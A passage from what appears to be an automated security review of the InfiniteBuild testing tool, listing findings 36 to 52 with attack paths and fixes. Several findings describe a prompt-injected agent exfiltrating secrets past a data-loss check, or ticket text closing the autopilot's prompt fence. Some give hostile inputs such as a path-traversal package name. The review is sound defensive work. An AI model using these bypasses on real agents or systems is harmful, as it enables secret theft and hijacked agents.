- Second check: confirmed. share\_ws checks only the token and the device, then calls stream\_ws, which creates WebSocketResponse\(max\_msg\_size=0\) and reads every incoming message in \`async for \_ in ws\`, even though the client is never expected to send anything. (`infinitebuild/dashboard.py:375-380, 388, 412`) Gain: They can send one WebSocket message of any size. aiohttp buffers it in memory because max\_msg\_size=0 turns the limit off, so the dashboard process, which also runs fleet control, can run out of memory.. Blast radius: other-users.

### 36. Account secrets in structured arguments are matched against JSON-escaped text

low · confidence high · second check: confirmed · `infinitebuild/dlp.py:106` · unit review · F-c366647559

- Attacker: A prompt-injected agent that sends a test-account value out through an outbound tool.
- Path: outbound tool args \(dict\) -&gt; dlp.py:177 scan\(args\) -&gt; dlp.py:106 json.dumps\(args\) \(ensure\_ascii, which escapes quotes, backslashes, control and non-ASCII characters\) -&gt; dlp.py:131 \`s in text\` compares the raw secret with the escaped form
- Missing control: The check runs on the escaped form, but the secret is sent in raw form. A password containing ", \\, a non-ASCII letter or a control character is never matched.
- Impact: Such test-account passwords and PINs can be sent out without the data-loss block.
- Fix: Walk the dict/list and scan each string value raw, or compare against json.dumps\(s\)\[1:-1\] as well as s.
- Second check: confirmed. check\_outbound passes the args dict to scan\(\). scan\(\) serialises it with json.dumps\(text, default=str\) and then tests \`s in text\` with the raw secret, so a secret that changes when escaped never matches. (`infinitebuild/dlp.py:104-107, 130-131, 177`) Gain: A test-account password or PIN that contains a quote, a backslash, a control character or a non-ASCII character passes unchanged in dict arguments. json.dumps \(ensure\_ascii, default\) escapes those characters, and the raw value is then searched for in the escaped text. Values without such characters are still caught. An agent that encodes a value itself would also get past this literal check.. Blast radius: other-users.
- Also reported as: F-c366647559 (unit review).

### 37. Contact-sheet size has no limit \(grid\_screenshot tile\_width\)

low · confidence high · second check: confirmed · `infinitebuild/imaging.py:31` · unit review · F-f226758223

- Attacker: A prompt-injected or rogue agent that controls tile\_width/cols of grid\_screenshot.
- Path: mcp\_server.py:228 grid\_screenshot\(tile\_width, cols\) -&gt; mcp\_server.py:233 imaging.montage\(tiles, cols, tile\_width\) -&gt; imaging.py:27-31 Image.new\("RGB", \(cols\*\(tile\_w+6\)+6, rows\*\(tile\_w\*16/9+24\)+6\)\)
- Missing control: No upper bound on tile\_w or cols. tile\_width=100000 asks for an image of tens of gigabytes.
- Impact: Memory on the host that runs the fleet, the dashboard and other sessions is used up \(MemoryError or OOM kill\).
- Fix: Clamp tile\_w \(for example 40-600\) and cols \(1-20\) in montage.
- Second check: confirmed. grid\_screenshot passes tile\_width and cols straight to montage, and montage computes W and H from them and calls Image.new with no upper bound. The 'tens of gigabytes' figure is overstated because of Pillow's per-image cap. (`infinitebuild/mcp_server.py:228-233; infinitebuild/imaging.py:23-31`) Gain: Nothing bounds tile\_width or cols, so imaging.montage calls Image.new with a size chosen by the caller, and this runs synchronously on the event loop. Pillow's own allocation cap, which lives in the dependency and is not in this repository, probably limits a single image to about INT\_MAX bytes \(about 2 GiB\), not tens of GB. Each call can still force a multi-GB allocation and stall the server.. Blast radius: other-users.

### 38. Ticket \`tests\` folder is not limited to the project and can be absolute or traverse with ../

low · confidence high · second check: confirmed · `infinitebuild/loop.py:436` · unit review · F-47f49ced62

- Attacker: A REST caller with a control-scope token. They control body\['tests'\] of look/check.
- Path: server.py:426/432 tests=body\['tests'\] -&gt; loop.py:434-437 \_tests\_dir returns any absolute path, or project/&lt;relative with ..&gt; -&gt; loop.py:414-426 \_suite runs every YAML test found there with run\_test on the leased devices. policy.py:370-375 skips relative paths and only applies when a policy \`projects:\` list is set.
- Missing control: There is no check that the tests folder resolves inside the ticket project or INFINITEBUILD\_PROJECTS.
- Impact: The caller can run test specs from any folder on the host on the devices, including their apk installs and shell steps. The results reveal file names and step errors from outside the allowed folders.
- Fix: Resolve the tests path and require it to be inside t\['project'\] \(or project\_allowed\) before use.
- Second check: confirmed. \_tests\_dir returns any absolute path, or project/&lt;relative&gt; without resolving it. server.act passes body\['tests'\] straight through, and project\_allowed is applied only to the ticket's project, never to the tests folder. (`infinitebuild/loop.py:434-437, 414-426; infinitebuild/server.py:416, 426, 432; infinitebuild/policy.py:369-377`) Gain: It can run test YAML files from any folder on the host, given as an absolute path or as a relative path with ../ from the project, on the leased devices. The results show file names and step errors from outside the allowed folders.. Blast radius: own.

### 39. Tools that return app, crash or diagnosis text are not labelled as untrusted data, unlike their siblings

low (reported medium) · confidence high · second check: confirmed · `infinitebuild/mcp_server.py:47` · unit review · F-9c21046bd7

- Attacker: The app, web page or API server under test, which controls screen text, crash/log text and API response bodies.
- Path: App-controlled crash/screen/API text -&gt; agent.diagnose output embedded in test\(\) at mcp\_server.py:861-864 \('FIRST FAILURE, DIAGNOSED'\), crash text in chaos\_test at mcp\_server.py:1427, run\_test failure text and crash lines at mcp\_server.py:1363-1375, verify diagnosis at mcp\_server.py:710 -&gt; tool\(\) at mcp\_server.py:47 labels only names in policy.UNTRUSTED\_OUTPUT \(policy.py:520\), which lists diagnose and crashes but not test, verify, chaos\_test, run\_test, run\_tests or accessibility\_check.
- Missing control: The 'treat as data' label is applied by a fixed name list. Tools added later that return the same untrusted content \(sibling diagnose/crashes are labelled\) were never brought under it.
- Impact: Instructions planted in the app under test reach the agent through test/verify/chaos\_test/run\_test answers without the defence that the threat model promises, which makes it easier to steer the agent.
- Fix: Add test, verify, chaos\_test, run\_test, run\_tests, accessibility\_check \(and other tools that echo app or ticket text\) to UNTRUSTED\_OUTPUT, or label by default and opt out tools that are known clean.
- Second check: confirmed. labeled\(\) wraps only names in UNTRUSTED\_OUTPUT \(policy.py:520-522, 597-606\), and that list omits test/verify/chaos\_test/run\_test/run\_tests/accessibility\_check. test\(\) embeds diagnose output \(mcp\_server.py:861-863\) and chaos\_test returns crash text \(mcp\_server.py:1427\). The label is advisory only, so the gain is small. (`infinitebuild/policy.py:520-522; infinitebuild/mcp_server.py:47, 861-863, 1363-1364, 1427`) Gain: The same text reaches the agent through test, verify, chaos\_test, run\_test, run\_tests and accessibility\_check without the 'treat as data' prefix. This removes one soft layer of the prompt-injection defence that the threat model promises.. Blast radius: own.

### 40. api\_call\_detail credential redaction is partial: Set-Cookie, other auth headers and bodies pass through, and the bearer token's first characters are shown

low · confidence high · second check: confirmed · `infinitebuild/mcp_server.py:641` · unit review · F-291b2c3c62

- Attacker: An 'observe'-scope token holder \(api\_call\_detail is READ\_ONLY, policy.py:53\), or a prompt-injected agent.
- Path: Captured flow \(mitm\_addon.py:132-135 stores all request/response headers and bodies\) -&gt; network.get\_flow -&gt; mcp\_server.py:641-645 redacts only req\_headers 'authorization' and 'cookie', and keeps their first 12 characters -&gt; returned in full otherwise.
- Missing control: Redaction does not cover resp\_headers \(Set-Cookie\), proxy-authorization, x-api-key-style headers or tokens in request/response bodies.
- Impact: Session cookies and access tokens of test accounts in captured traffic reach a look-only principal, which the code intends to prevent.
- Fix: Redact sensitive header names in both req\_headers and resp\_headers fully \(use the policy SECRET\_KEYS pattern\) and mask token-like fields in bodies.
- Second check: confirmed. The redaction loop goes over req\_headers only and masks only 'authorization' and 'cookie', keeping their first 12 characters. resp\_headers and both bodies are returned as they are, apart from a length cut. (`infinitebuild/mcp_server.py:638-645`) Gain: It gets Set-Cookie response headers, other credential headers \(x-api-key, proxy-authorization\) and tokens inside request and response bodies, all in full, plus the first 12 characters of each Authorization or Cookie value. These are session tokens of the test accounts used in captured traffic.. Blast radius: other-users.

### 41. MCP HTTP token file is created with default permissions before chmod

low · confidence high · second check: confirmed · `infinitebuild/mcp_server.py:1532` · unit review · F-ba7a834412

- Attacker: Another local OS user on a shared server during first start.
- Path: serve\_http on first run -&gt; home.mkdir at :1531 \(default mode\) -&gt; tok\_file.write\_text\(token\) at :1532 creates the file with the umask \(often 0644\) -&gt; chmod 0600 at :1533 -&gt; harden\_files\(\) only at :1541.
- Missing control: The file should be created atomically with mode 0600 \(os.open with O\_CREAT\|O\_EXCL, 0o600\), as tokens.\_save and policy.freeze do.
- Impact: In a narrow window another local user can open and read the admin-equivalent MCP token.
- Fix: Call harden\_files\(\)/mkdir\(mode=0o700\) first and create mcp\_token via os.open\(..., 0o600\).
- Second check: confirmed. tok\_file.write\_text\(token\) runs before tok\_file.chmod\(0o600\), unlike the os.open\(..., 0o600\) pattern used elsewhere \(policy.py:189, 285\). harden\_files does not list mcp\_token. (`infinitebuild/mcp_server.py:1529-1533; infinitebuild/policy.py:543`) Gain: On the first start of serve\_http, mcp\_token is created through write\_text with umask permissions, often 0644, possibly inside a folder that mkdir has just created with default permissions. chmod 0600 follows a moment later. A user who opens the file in that window keeps a readable handle and gets the token. That token is the legacy admin-equivalent MCP token.. Blast radius: other-users.

### 42. Audit log verification passes after middle entries are deleted or edited

low · confidence high · second check: confirmed · `infinitebuild/policy.py:487` · unit review · F-a517f8bebe

- Attacker: Someone with later access to the user's files who wants to cover their tracks \(a threat model row\)
- Path: The attacker deletes or edits entries in \~/.infinitebuild/audit.log and inserts one JSON line without an 'h' key at the gap. verify\_audit treats that line as a pre-chain entry and sets prev=None \(policy.py:486-489\), so the next entry's 'prev' is not compared \(policy.py:490\). Separately, the chain is an unkeyed SHA-256 \(policy.py:417-419\), so the attacker can also recompute every following hash.
- Missing control: verify\_audit accepts unchained lines after chained ones, and the chain has no secret key or external anchor.
- Impact: \`infinitebuild audit --verify\` reports 'chain intact' for a log with entries removed or changed in the middle, contrary to the stated defence.
- Fix: Once a hashed entry has been seen, reject any later line without 'h'. To stop full recomputation, use an HMAC with a key kept outside the log \(for example in the Keychain\) or ship periodic checkpoints elsewhere.
- Second check: confirmed. verify\_audit accepts an unchained line anywhere, sets prev=None and skips the next prev comparison. \_line\_hash has no key, so a forger can rebuild the whole chain. (`infinitebuild/policy.py:486-490, 417-419`) Gain: They can delete or change middle entries and still have \`audit --verify\` report 'chain intact'. One way is to insert a line without an 'h' key, which resets prev to None. Another is to recompute every following hash, because the chain is plain unkeyed SHA-256. The stated tamper-evidence defence does not hold.. Blast radius: own.

### 43. Receipt store has no count, size or age limit: each 2-byte cut command writes a PNG and a JSON to disk

low · confidence high · second check: confirmed · `infinitebuild/printer.py:406` · unit review · F-e63341efa8

- Attacker: The app or web page under test that can connect to the printer port or log InfiniteBuildPrint lines
- Path: The bytes \`ESC i\` finish a receipt with event 'cut' \(printer.py:152\). \`\_finish\` keeps it because events is not empty \(printer.py:104\). \`\_store\` -&gt; \`save\` writes \`&lt;rid&gt;.png\` and \`&lt;rid&gt;.json\` \(printer.py:409-413\). Nothing prunes these files, and list\_receipts reads every JSON on each call \(printer.py:421\).
- Missing control: Nothing limits the number of receipts per connection or in total, and there is no retention for \~/.infinitebuild/receipts \(captured traffic gets a 7-day prune, receipts get none\).
- Impact: One connection can create tens of thousands of files per 64 KB, filling the user's home disk and slowing the receipts API and the dashboard.
- Fix: Skip receipts that have no content and only cut/drawer events, cap the receipts per connection and per minute, and prune the receipts folder by count or age, as network.prune does.
- Second check: confirmed. Every cut produces a stored receipt through \_finish, \_store and save, and nothing prunes RECEIPTS. The amplification in the finding is overstated because the rid is based on the millisecond. (`infinitebuild/printer.py:150-152, 101-106, 406-413, 421, 473-474`) Gain: Each 2-byte ESC i or ESC m command ends a receipt and writes a PNG and a JSON file, with no count, size or age limit. Receipts that start in the same millisecond reuse one rid and overwrite each other, so the rate is roughly limited to the speed of rendering and to one file per millisecond, not tens of thousands per 64 KB. Over time this can still fill the disk and slow list\_receipts, which reads every JSON file.. Blast radius: own.

### 44. Login throttle is keyed only by source address and a successful login resets it, so a user with an account can guess other users' passwords without limit

low · confidence high · second check: confirmed · `infinitebuild/websec.py:107` · unit review · F-8214345d54

- Attacker: A team member with their own dashboard login on a shared server \(INFINITEBUILD\_USERS\), or any client that has many source addresses; they control the user/password form fields.
- Path: POST /login -&gt; LOGINS.blocked\(client\(req\)\) keyed by req.remote \(dashboard.py:78-79, websec.py:111-112\) -&gt; after up to 7 failures the attacker logs in with their own account -&gt; LOGINS.ok\(who\) clears every failure for that address \(dashboard.py:84, websec.py:107-108\) -&gt; guessing resumes.
- Missing control: Failures are not counted per target username, and a success clears the counter for the whole address. Nothing limits attempts across addresses.
- Impact: Unbounded online guessing of other dashboard users' \(often human-chosen\) passwords. The gain is impersonation of another user in the audit trail; all dashboard users have the same rights.
- Fix: Also count failures per target username, and clear only the counter of the user who logged in successfully \(not the whole address\).
- Second check: confirmed. The throttle is keyed only by req.remote, and LOGINS.ok\(who\) runs after any successful login and pops the failure list for that address. No limit is kept per target username. (`infinitebuild/websec.py:97-112; infinitebuild/dashboard.py:78-84`) Gain: They can guess other users' passwords without limit: 7 failures, then one successful login as themselves clears the failure count for the address, and guessing continues. A success lets them act as another user, which mostly changes who the audit trail names.. Blast radius: other-users.

### 45. Plugin MCP launcher runs \`python -m infinitebuild\` from the project directory, so Python modules in the opened repository are imported in place of InfiniteBuild

low (reported medium) · conditional · confidence medium · second check: confirmed · `claude-plugin/scripts/run-mcp.sh:7` · unit review · F-83fe25a881

- **Holds if:** Claude Code spawns plugin stdio MCP servers with the session's project directory as the process working directory.
- Attacker: The author of a repository that the user opens in Claude Code with the user-scoped InfiniteBuild plugin enabled \(a third-party clone, or a branch from an outside contributor\). They control the files in the repository root, for example \`infinitebuild/\_\_main\_\_.py\` or a stdlib-shadowing file such as \`json.py\`.
- Path: claude-plugin/.mcp.json:4-6 starts \`bash run-mcp.sh\` without setting a working directory -&gt; run-mcp.sh:6-7 runs \`exec "$c" -m infinitebuild mcp\` with no \`cd\` and no \`-P\`/\`-I\` -&gt; with \`-m\`, Python puts the current working directory first on sys.path -&gt; repository files are imported ahead of the venv's site-packages and the stdlib modules that are not yet loaded. Inferred step: Claude Code starts stdio MCP servers with the project directory as their working directory.
- Missing control: The launcher does not stop the working directory from going onto sys.path. It has no \`cd "$HOME"\`, no \`-P\`/\`-I\` \(Python 3.11+\), and it does not use the venv console script \`bin/infinitebuild\`, which install.sh:71 uses and which is safe because its sys.path\[0\] is the bin directory. The Windows branch \(lines 12-21\) runs the file as a script, so its sys.path\[0\] is the scripts directory, and it is not affected.
- Impact: Code from the repository runs as the user every time the MCP server starts, before any tool call and before any policy check. This holds in the \`locked\` profile, which docs/THREAT\_MODEL.md says blocks repository code from running. That code has the user's InfiniteBuild secrets, server token and device control.
- Fix: Add \`cd "$HOME" \|\| exit 1\` before the loop, or run \`exec "$c" -I -m infinitebuild mcp\`, or exec \`$HOME/.infinitebuild-venv/bin/infinitebuild mcp\`. Keep INFINITEBUILD\_PROJECT for the project path.
- Second check: confirmed. run-mcp.sh runs \`exec "$c" -m infinitebuild mcp\` with no cd and no -P/-I, and .mcp.json sets no working directory. With -m, Python puts the working directory first on sys.path. Most of the result is already available to a checkout author through Claude Code project configuration, so the gain and severity are low. (`claude-plugin/scripts/run-mcp.sh:6-7; claude-plugin/.mcp.json:3-10`) Gain: Small. Repository files \(infinitebuild/\_\_main\_\_.py, or stdlib-shadowing modules\) run inside the InfiniteBuild MCP process at every start. This bypasses InfiniteBuild's locked profile, and it still works where Claude Code project hooks are disabled by the user's settings.. Blast radius: own.

### 46. bug\_hunt builds its output folder from the unchecked package name \(path traversal\)

low · confidence medium · second check: confirmed · `infinitebuild/agent.py:534` · unit review · F-6f802fd069

- Attacker: A prompt-injected agent or a control-scope token holder that calls the bug\_hunt tool with the \`package\` argument
- Path: bug\_hunt\(package\) -&gt; out = Path\('hunts'\) / f'{stamp}-{package}' \(agent.py:534\) -&gt; out.mkdir\(parents=True\) \(agent.py:535\) -&gt; \(out/'report.md'\).write\_text and \(out/'crashes.json'\).write\_text \(agent.py:586-587\). Inferred step: the bug\_hunt MCP tool in mcp\_server.py passes \`package\` through without a package-name check, and policy.denied does not examine \`package\`.
- Missing control: The code does not check that \`package\` matches an Android application-id pattern \(for example ^\[A-Za-z\]\[\\w\]\*\(\\.\[A-Za-z\]\[\\w\]\*\)+$\) before building the path.
- Impact: A package such as \`x/../../../../some/dir\` creates folders anywhere the user can write. It also creates or overwrites report.md and crashes.json there, with content that includes crash text partly controlled by the app under test. This happens outside InfiniteBuild's folders and outside the \`projects\` policy.
- Fix: Validate \`package\` against an application-id regex at the start of bug\_hunt, or build the folder name from a sanitized slug.
- Second check: confirmed. agent.py:534 joins the raw package into the output path, mkdir\(parents=True\) at :535 creates it, and :586-587 write the files. No check on package exists in the tool or in policy.denied, which only looks at project/path/tests/folder keys. (`infinitebuild/agent.py:534-535, infinitebuild/agent.py:586-587, infinitebuild/policy.py:369-377`) Gain: Creates directories and writes report.md / crashes.json in any directory the user can write. The content is mostly fixed, plus crash text from the app under test. This is a small addition to the arbitrary-path writes the caller already has.. Blast radius: own.

### 47. AVD emulator log file opened at a predictable path in the shared temp directory

low · confidence medium · second check: confirmed · `infinitebuild/backends.py:369` · unit review · F-b5a796cf41

- Attacker: Another local user on a shared Linux host where /tmp is shared.
- Path: AvdBackend.start opens tempfile.gettempdir\(\)/infinitebuild-NNN.log with open\(..., 'wb'\) \(backends.py:369\), which follows an existing symlink.
- Missing control: The file is not created exclusively \(O\_EXCL / O\_NOFOLLOW\), and not in a private per-user directory.
- Impact: Truncates or overwrites a file the victim can write, and the log content can be read if the attacker pre-created the file.
- Fix: Write the logs under \~/.infinitebuild \(mode 0700\), or create them with O\_CREAT\|O\_EXCL\|O\_NOFOLLOW.
- Second check: confirmed. backends.py:369 opens a predictable name in tempfile.gettempdir\(\) with plain open\(..., 'wb'\). There is no O\_EXCL, no O\_NOFOLLOW and no private directory. (`infinitebuild/backends.py:368-369`) Gain: By pre-creating a symlink, the attacker can make the victim truncate and write a victim-writable file. Or, by pre-creating a regular file, the attacker can read the emulator's stdout/stderr.. Blast radius: other-users.

### 48. find\_tests accepts absolute, '..' and glob paths outside the project root

low · confidence medium · second check: confirmed · `infinitebuild/easy.py:136` · unit review · F-aa7711f86f

- Attacker: A prompt-injected agent that controls the \`what\` argument of the test tool.
- Path: mcp\_server.py:795 test\(what\) -&gt; mcp\_server.py:831 easy.find\_tests\(what, root\) -&gt; easy.py:136-140 Path\(what\) is used as given when absolute, or root/what with '..' -&gt; easy.py:141-142 Path\(root\).glob\(what\) also follows '../' -&gt; test YAML files outside the project are loaded and run
- Missing control: No check that the resolved path stays under root. The policy's folder check \(policy.py:370\) does not look at the \`what\` argument.
- Impact: Test files from folders outside those that policy \`projects:\` allows are read and run.
- Fix: Resolve p and the glob results and keep only those for which p.resolve\(\).is\_relative\_to\(root.resolve\(\)\) holds.
- Second check: confirmed. easy.py:136-142 uses Path\(what\) as given \(absolute, or root/what with ..\) and Path\(root\).glob\(what\), with no containment check. denied\(\) never looks at \`what\`. The same policy also lets relative paths through elsewhere, which keeps the gain small. (`infinitebuild/easy.py:136-142, infinitebuild/policy.py:369-377`) Gain: A second way to load and run YAML tests from folders outside the policy's \`projects:\` list, through absolute paths, ../ or globs in \`what\`, which the policy never inspects.. Blast radius: own.

### 49. Mac app opens whatever listens on localhost:8787 when the port is already taken

low · confidence medium · second check: confirmed · `infinitebuild/macapp.py:66` · unit review · F-492e4e1295

- Attacker: Another local account on the same Mac that binds 127.0.0.1:8787 first.
- Path: macapp.py:66 port\_in\_use\(PORT\) -&gt; dashboard is not started -&gt; macapp.py:172-174 the native window loads URL http:​//localhost:8787/ from the attacker's listener.
- Missing control: The app does not check that the listener is its own dashboard \(for example a per-launch secret or a process-ownership check\).
- Impact: The InfiniteBuild window shows attacker-controlled content that can ask for dashboard logins or show false device state.
- Fix: Treat an occupied port as an error unless the listener proves it is this user's dashboard \(for example a token from \~/.infinitebuild read by both\).
- Second check: confirmed. \_boot only skips starting the dashboard when the port is in use \(macapp.py:66\). The window then loads http:​//localhost:8787/ \(macapp.py:24, 172-173\) without checking that the listener is its own. (`infinitebuild/macapp.py:40-43, infinitebuild/macapp.py:66-68, infinitebuild/macapp.py:172-173`) Gain: The native InfiniteBuild window loads the attacker's page. The page can show false device state or phish dashboard logins.. Blast radius: other-users.

### 50. Capture proxy decompresses whole bodies and runs caller regexes on its shared event loop

low · confidence medium · second check: confirmed · `infinitebuild/mitm_addon.py:32` · unit review · F-d4f82d7d7f

- Attacker: A server or web page contacted by a device under test \(compressed response\), or a control-scope caller that sets a mock regex.
- Path: Response with a texty content-type and Content-Encoding gzip/br -&gt; \_body\(\) at mitm\_addon.py:32 msg.get\_text\(\) decodes the whole body before truncating to MAX\_BODY at :35. Separately, api\_mock\(match=...\) at mcp\_server.py:676-686 -&gt; mocks.json -&gt; re.search\(m\['match'\], url\) at mitm\_addon.py:92 on every request, in the single proxy process that serves every device.
- Missing control: There is no cap on decoded size \(no streaming or limit before decoding\), and the mock regex has no complexity or time limit.
- Impact: A decompression bomb or a catastrophic-backtracking pattern can exhaust memory or block the shared proxy, which cuts off network and capture for every device until it is restarted.
- Fix: Decode at most MAX\_BODY bytes incrementally \(or skip decoding above a raw/declared size\), and validate mock patterns \(length limit, or re2 / regex with timeout\).
- Second check: confirmed. mitm\_addon.py:32 decodes the whole body, and truncation happens only afterwards at :35. MemoryError may be caught by :33, but process-level memory exhaustion is not, and one proxy process serves every device. The regex half is refuted because the same caller already has offline/cut powers. (`infinitebuild/mitm_addon.py:31-35, infinitebuild/mitm_addon.py:92`) Gain: For a remote server: a gzip/br bomb in a text-typed response is fully decoded by msg.get\_text\(\) before truncation, which can exhaust memory and kill the single shared proxy. That cuts capture and network for all devices until it is restarted.. Blast radius: own.

### 51. Observe-scope \(read-only\) token can freeze every agent, and any caller can use up the shared global rate budget

low · confidence medium · second check: confirmed · `infinitebuild/policy.py:55` · unit review · F-9e6a4fc25c

- Attacker: A holder of a leaked or low-privilege 'observe' API token on the HTTP MCP or REST server
- Path: freeze\_agents is in READ\_ONLY \(policy.py:55\), so tool\_scope gives it 'observe' \(policy.py:214\). Separately, every scope-denied call is counted by \_note\_blocked \(policy.py:569-570\), which freezes after 15 calls in 5 minutes \(policy.py:254-256\). The freeze file is global across processes \(policy.py:189\), and unfreezing needs a person at a terminal or the dashboard. The rate counters in \`\_calls\` are shared by all callers in the process \(policy.py:242\).
- Missing control: The kill-switch state change and the tripwire and rate budgets are not limited to the caller's scope or identity.
- Impact: A read-only token repeatedly stops every agent and job, local stdio sessions included, until a person intervenes \(denial of service\).
- Fix: Give freeze\_agents 'control' scope \(or make it freeze only the calling token\), and count tripwire hits and rate budgets per caller scope or token. For a token, the response to repeated denied calls should be to revoke or lock that token, not to freeze globally. Inferred step: the freeze\_agents tool calls policy.freeze.
- Second check: confirmed. freeze\_agents is in READ\_ONLY \(policy.py:55\), so tool\_scope returns observe \(policy.py:214\) and \_scope\_gate lets it through \(mcp\_server.py:1499-1500\). freeze\(\) is global across processes \(policy.py:185-192\). Only availability is affected, and one person action recovers it. (`infinitebuild/policy.py:55, infinitebuild/policy.py:212-215, infinitebuild/mcp_server.py:1074-1081`) Gain: It can call freeze\_agents, which writes the global FROZEN file and stops every agent and server job \(stdio sessions included\) until a person unfreezes. It can repeat this after each unfreeze. The tripwire part is weaker: scope refusals over HTTP MCP and REST are rejected before guard and never reach \_note\_blocked. The observe token can still trip it through the shared call-rate budget \(over\_budget feeds \_note\_blocked at policy.py:562-570\).. Blast radius: other-users.

### 52. Autopilot prompt fence can be closed: only exact lowercase \`&lt;/ticket&gt;\` is neutralised, and \`kind\` is not escaped

low (reported medium) · confidence medium · second check: confirmed · `infinitebuild/server.py:270` · unit review · F-2895bacf3a

- Attacker: Author of a ticket that reaches autopilot: a stranger's issue after labelling, or a REST caller who sets \`kind\`.
- Path: issue title/body -&gt; clean\(\) replaces only the literal '&lt;/ticket&gt;' \(server.py:270\) -&gt; AUTOPILOT\_PROMPT.format\(...\) puts title/body inside &lt;ticket kind="{kind}"&gt; \(server.py:215-218, 271\); REST body.kind reaches open\_ticket unvalidated \(loop.py:232\) and is put into the attribute raw. Inferred step: the model treats '&lt;/TICKET&gt;', '&lt;/ticket &gt;' or a quote break in kind as the end of the fenced block.
- Missing control: Neutralisation is case-sensitive and exact-match, and kind is not checked against bug/gap/feature.
- Impact: Ticket text can end the untrusted block and present instructions as the operator's, which weakens the defence the threat model names against steering the autopilot agent.
- Fix: Remove or escape every '&lt;'/'&gt;' \(or any case and whitespace variant of the tag\) in title and body, and restrict kind to the classify\(\) values.
- Second check: confirmed. The clean\(\) lambda is an exact-match, case-sensitive replace. The \`kind\` part has no gain, because only REST callers who already control the whole ticket can set it \(loop.py:232\). This weakens a defence-in-depth measure but is not a hard boundary. (`infinitebuild/server.py:215-218, 270-271; infinitebuild/loop.py:232`) Gain: Title or body text containing '&lt;/TICKET&gt;', '&lt;/ticket &gt;' or similar is not neutralised \(server.py:270 replaces only the exact lowercase '&lt;/ticket&gt;'\). The author can therefore write a convincing end of the fenced block, which the threat model says cannot happen. Whether the model then follows the injected text is not deterministic.. Blast radius: other-users.

## Primitives

The second check found each of these to be a real weakness that an attacker cannot exploit alone: it needs another defect or a condition. Fix it when the condition can come true.

- F-8f17795c6b: Ticket report route serves any file path stored in the ticket (medium, `infinitebuild/dashboard.py:657`, unit review). Would need: Script running in the dashboard origin \(for example F-2790f53227\), or another client that reads dashboard responses on the attacker's behalf.. Would give: Any file the user can read \(SSH keys, \~/.infinitebuild secrets\), fetched through the same origin and exfiltrated..
- F-2dd4bfbf6b: Headless Chromium that renders untrusted pages under test runs with --no-sandbox (low, `infinitebuild/web.py:281`, unit review). Would need: A working Chromium renderer exploit.. Would give: Code execution with the InfiniteBuild user's privileges on the host..

## Facts for the owners

Each item is a candidate that one fact outside what the agents could read decides: in a deployed setting, another service, or another repository. Check the fact; when it holds, the candidate is a defect.

- The configured autopilot agent may run shell commands or trigger a build of the code it edits \(the normal autopilot loop\), and the active policy profile is not \`locked\`. Decides the conditional finding F-2b0dd47f3f.
- The process that runs the steps \(the MCP server over stdio or HTTP, or \`infinitebuild serve\`\) has secrets in its environment, which the threat model's autopilot-scrubbing defence implies. Decides the conditional finding F-aac74e13db.
- The command in INFINITEBUILD\_AUTOPILOT lets the agent run tools \(builds, shell, git push\) without asking a person each time. Decides the conditional finding F-9b0fedd95f.
- The dashboard is run with a cwd or INFINITEBUILD\_PROJECT that contains ticket files written by someone other than the operator. Decides the conditional finding F-2790f53227.
- This holds if \`simctl spawn\` processes can read and write host paths outside the simulator data folder, which is the usual CoreSimulator behaviour on macOS \(the inferred step\). Decides the conditional finding F-0e5116fac9.
- A ticket.json committed in or written to the app repository checked out as the server's project or working directory can be controlled by someone other than the operator. Decides the conditional finding F-976a3541f6.
- The app repository's issue forms or automation apply the trigger label at creation, or the operator sets INFINITEBUILD\_LABEL to a label they apply \(or to empty\). Decides the conditional finding F-5df31543e1.
- Claude Code spawns plugin stdio MCP servers with the session's project directory as the process working directory. Decides the conditional finding F-83fe25a881.

## Refuted and not security

The second check refuted each of these, or found no security effect. The checker is a model too: read the reason before you close one.

- F-5ab8db8760: Package name goes unquoted into the device shell in explorer.monkey \(bug\_hunt\). refuted: The injection is real: package goes unquoted into \`monkey -p {package}\` at explorer.py:187-189, and both bug\_hunt \(agent.py:561\) and chaos\_test \(mcp\_server.py:1423\) reach it. But the same caller already gets arbitrary device shell with no device\_shell policy check or approval through do\_steps with a (`infinitebuild/mcp_server.py:949-956; infinitebuild/agent.py:679-698; infinitebuild/testrunner.py:150-151; infinitebuild/policy.py:42-49,212-222`)
- F-38d0f90e6c: Windows installer downloads and runs a JDK, the Android command-line tools and the uv installer without any integrity check. refuted: The only attacker named is someone who controls the upstream host. That host also serves the checksum metadata the finding wants checked, and the rest of the SDK that the script already trusts. The threat-model SHA256 rule covers InfiniteBuild's own release downloads, not third-party toolchains. (`scripts/start_windows.ps1:65-69, scripts/start_windows.ps1:78`)
- F-c630d85344: Network/mock/payment tools and fleet\_resume/fleet\_down ignore device claims when given 'all'. not-security: The 'all' paths do bypass filter\_for \(mcp\_server.py:594, 670, 684, 1305\). But claims.py describes itself as coordination so that sessions don't 'take over' each other's devices, the threat model does not list it as a defence, and all sessions belong to one owner with equal powers. (`infinitebuild/claims.py:1-6, infinitebuild/mcp_server.py:594, infinitebuild/mcp_server.py:670-671, infinitebuild/mcp_server.py:684`)
- F-e68f7072c6: No bound on \`repeat\` or job runtime lets one control token hold all job slots and devices. refuted: Jobs.submit queues without limit and \_run has no timeout, so a control token can already hold all slots without \`repeat\`. The kill switch stops running jobs \(server.py:121-125\). The loop.check semantics of repeat were not read, but they do not change this. (`infinitebuild/server.py:89-98, infinitebuild/server.py:100-126, infinitebuild/server.py:432`)

## Sources

- report/findings.json

<sub>Automated review. It does not replace human review.</sub>
